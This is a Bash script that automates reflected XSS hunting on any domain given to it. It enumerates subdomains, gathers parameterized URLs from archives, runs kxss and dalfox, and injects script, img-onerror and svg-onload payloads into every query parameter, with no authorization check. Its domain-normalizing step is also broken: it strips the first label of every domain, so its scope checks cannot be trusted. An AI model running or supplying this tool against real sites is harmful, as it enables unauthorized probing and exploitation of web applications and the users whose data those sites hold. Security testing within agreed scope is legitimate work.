#!/usr/bin/env bash

set -Eeuo pipefail

OUT="${OUTPUT_DIR:-$HOME/output-xss}"
NOTIFY_ENABLED="${NOTIFY_ENABLED:-1}"
DOMAIN=""
TARGET_FILE=""

RED="\033[31m"; GREEN="\033[32m"; YELLOW="\033[33m"
BOLD="\033[1m"; RESET="\033[0m"

usage() {
    cat <<'EOF'
Usage:
  ./x.sh -d example.com
  ./x.sh -dl targets.txt

Options:
  -d <domain>       Scan one domain
  -dl <file>        Scan domains listed one per line
  -o <directory>    Output directory (default: $HOME/output-xss)
  -h, --help        Show this help
EOF
}

log() { printf '%b\n' "$*" >&2; }
have() { command -v "$1" >/dev/null 2>&1; }

notify_hit() {
    local file="$1" tag="$2"
    [ -s "$file" ] || return 0
    [ "$NOTIFY_ENABLED" = "1" ] || return 0
    if have notify; then
        head -n 1 "$file" | sed "s|^|[$tag] |" | notify --silent 2>/dev/null || true
    fi
}

normalize_domain() {
    local value="$1"
    value="${value#*://}"
    value="${value%%/*}"
    value="${value%%:*}"
    value="${value%.}"
    value="${value#*.}" # remove a leading wildcard
    printf '%s\n' "$value" | tr '[:upper:]' '[:lower:]' | sed 's/[[:space:]\*]//g'
}

in_scope() {
    local url="$1" host
    host="$(printf '%s\n' "$url" | sed -E 's#^[a-zA-Z]+://([^/:?#]+).*#\1#' | tr '[:upper:]' '[:lower:]')"
    [ "$host" = "$DOMAIN" ] || [[ "$host" == *".$DOMAIN" ]]
}

preflight() {
    local missing=() tool
    for tool in curl jq python3 sort; do
        have "$tool" || missing+=("$tool")
    done
    if [ "${#missing[@]}" -gt 0 ]; then
        log "${RED}Missing required tools:${RESET} ${missing[*]}"
        exit 1
    fi
    for tool in httpx subfinder amass waybackurls gauplus kxss dalfox notify; do
        have "$tool" || log "${YELLOW}(optional) not found:${RESET} $tool"
    done
}

collect_subdomains() {
    local result="$WORKDIR/subdomains.txt"
    : > "$result"
    log "${BOLD}${GREEN}Collecting subdomains for $DOMAIN${RESET}"

    curl -fsSL --max-time 30 "https://crt.sh/?q=%25.$DOMAIN&output=json" |
        jq -r '(.[]? .name_value // empty)' 2>/dev/null |
        tr ' ' '\n' |
        sed 's/^\.//; s/^\*\.//' |
        awk -v d="$DOMAIN" 'length($0)>0 && ($0==d || index($0,"."d)==length($0)-length(d))' |
        sort -u >> "$result" || true

    if have subfinder; then
        subfinder -d "$DOMAIN" -silent 2>/dev/null | sort -u >> "$result" || true
    fi
    if have amass; then
        amass enum -passive -d "$DOMAIN" 2>/dev/null | sort -u >> "$result" || true
    fi

    awk -v d="$DOMAIN" 'length($0)>0 && ($0==d || index($0,"."d)==length($0)-length(d))' "$result" |
        sed 's/[[:space:]\*]//g' | tr '[:upper:]' '[:lower:]' | sort -u -o "$result"
}

collect_urls() {
    local subdomains="$WORKDIR/subdomains.txt" urls="$WORKDIR/urls.txt"
    : > "$urls"; : > "$WORKDIR/alive.txt"
    [ -s "$subdomains" ] || { log "${YELLOW}No subdomains found${RESET}"; : > "$WORKDIR/param-urls.txt"; return 0; }

    if have httpx; then
        httpx -silent -l "$subdomains" -mc 200,204,301,302,307,401,403 2>/dev/null |
            sort -u > "$WORKDIR/alive.txt" || true
        cat "$WORKDIR/alive.txt" >> "$urls"
    fi
    if have waybackurls; then
        cat "$subdomains" | waybackurls 2>/dev/null | sort -u >> "$urls" || true
    fi
    if have gauplus; then
        cat "$subdomains" | gauplus -subs -t 20 2>/dev/null | sort -u >> "$urls" || true
    fi

    while IFS= read -r url; do
        in_scope "$url" && printf '%s\n' "$url"
    done < "$urls" | sed -E 's/[[:space:]#].*$//' | awk '!seen[$0]++' | sort -u -o "$urls"

    grep -E '[?&][^=[:space:]&]+=' "$urls" | sort -u -o "$WORKDIR/param-urls.txt" || : > "$WORKDIR/param-urls.txt"
}

run_kxss() {
    local input="$WORKDIR/param-urls.txt" output="$VULNS/kxss.txt"
    : > "$output"
    [ -s "$input" ] || return 0
    if have kxss; then
        kxss < "$input" 2>/dev/null | awk '/https?:\/\//{print}' | sort -u > "$output" || true
        notify_hit "$output" "Possible reflection (kxss)"
    fi
}

run_dalfox() {
    local input="$WORKDIR/param-urls.txt" output="$VULNS/dalfox.txt"
    : > "$output"
    [ -s "$input" ] || return 0
    if have dalfox; then
        dalfox pipe --no-color < "$input" 2>/dev/null | sort -u > "$output" || true
        notify_hit "$output" "Dalfox finding"
    fi
}

test_reflections() {
    local input="$WORKDIR/param-urls.txt" output="$VULNS/reflected-xss.txt"
    : > "$output"
    [ -s "$input" ] || return 0

    local payload url candidate body
    local -a payloads=(
        '"><script>confirm(25)</script>'
        '"><img src=x onerror=confirm(25)> '
        '"><svg/onload=confirm(25)>'
    )

    while IFS= read -r url; do
        for payload in "${payloads[@]}"; do
            while IFS= read -r candidate; do
                body="$(mktemp)"
                if curl -fsSL --max-time 12 --path-as-is --insecure "$candidate" > "$body" 2>/dev/null &&
                    grep -Fq "${payload% }" "$body"; then
                    printf '%s | %s\n' "$candidate" "${payload% }" >> "$output"
                fi
                rm -f "$body"
            done < <(python3 - "$url" "$payload" <<'PY'
import sys
from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit

url, payload = sys.argv[1:3]
parts = urlsplit(url)
params = parse_qsl(parts.query, keep_blank_values=True)
seen = set()
for name, _ in params:
    if name in seen:
        continue
    seen.add(name)
    altered = [(n, payload if n == name else v) for n, v in params]
    print(urlunsplit((parts.scheme, parts.netloc, parts.path, urlencode(altered, doseq=True), parts.fragment)))
PY
)
        done
    done < "$input"

    sort -u -o "$output" "$output"
    notify_hit "$output" "Reflected XSS candidate"
}

write_summary() {
    {
        echo "XSS scan summary: $DOMAIN"
        echo "Subdomains: $(wc -l < "$WORKDIR/subdomains.txt")"
        echo "Alive hosts: $(wc -l < "$WORKDIR/alive.txt")"
        echo "URLs: $(wc -l < "$WORKDIR/urls.txt")"
        echo "Parameter URLs: $(wc -l < "$WORKDIR/param-urls.txt")"
        echo "kxss findings: $(wc -l < "$VULNS/kxss.txt")"
        echo "Dalfox findings: $(wc -l < "$VULNS/dalfox.txt")"
        echo "Reflected candidates: $(wc -l < "$VULNS/reflected-xss.txt")"
    } | tee "$WORKDIR/summary.txt"
}

scan_domain() {
    DOMAIN="$(normalize_domain "$1")"
    [ -n "$DOMAIN" ] || { log "${RED}Invalid domain${RESET}"; return 1; }
    WORKDIR="$OUT/$DOMAIN"; VULNS="$WORKDIR/vulns"
    mkdir -p "$WORKDIR" "$VULNS"

    collect_subdomains
    collect_urls
    run_kxss
    run_dalfox
    test_reflections
    write_summary
}

parse_args() {
    while [ "$#" -gt 0 ]; do
        case "$1" in
            -d) DOMAIN="$2"; shift 2 ;;
            -dl) TARGET_FILE="$2"; shift 2 ;;
            -o) OUT="$2"; shift 2 ;;
            -h|--help) usage; exit 0 ;;
            *) log "${RED}Unknown option:${RESET} $1"; usage; exit 1 ;;
        esac
    done
    [ -n "$DOMAIN" ] || [ -n "$TARGET_FILE" ] || { usage; exit 1; }
    [ -z "$TARGET_FILE" ] || [ -f "$TARGET_FILE" ] || { log "${RED}Target file not found:${RESET} $TARGET_FILE"; exit 1; }
}

main() {
    parse_args "$@"
    preflight
    mkdir -p "$OUT"
    if [ -n "$DOMAIN" ]; then
        scan_domain "$DOMAIN"
    else
        while IFS= read -r target || [ -n "$target" ]; do
            target="$(normalize_domain "$target")"
            [ -n "$target" ] && scan_domain "$target"
        done < "$TARGET_FILE"
    fi
}

main "$@"
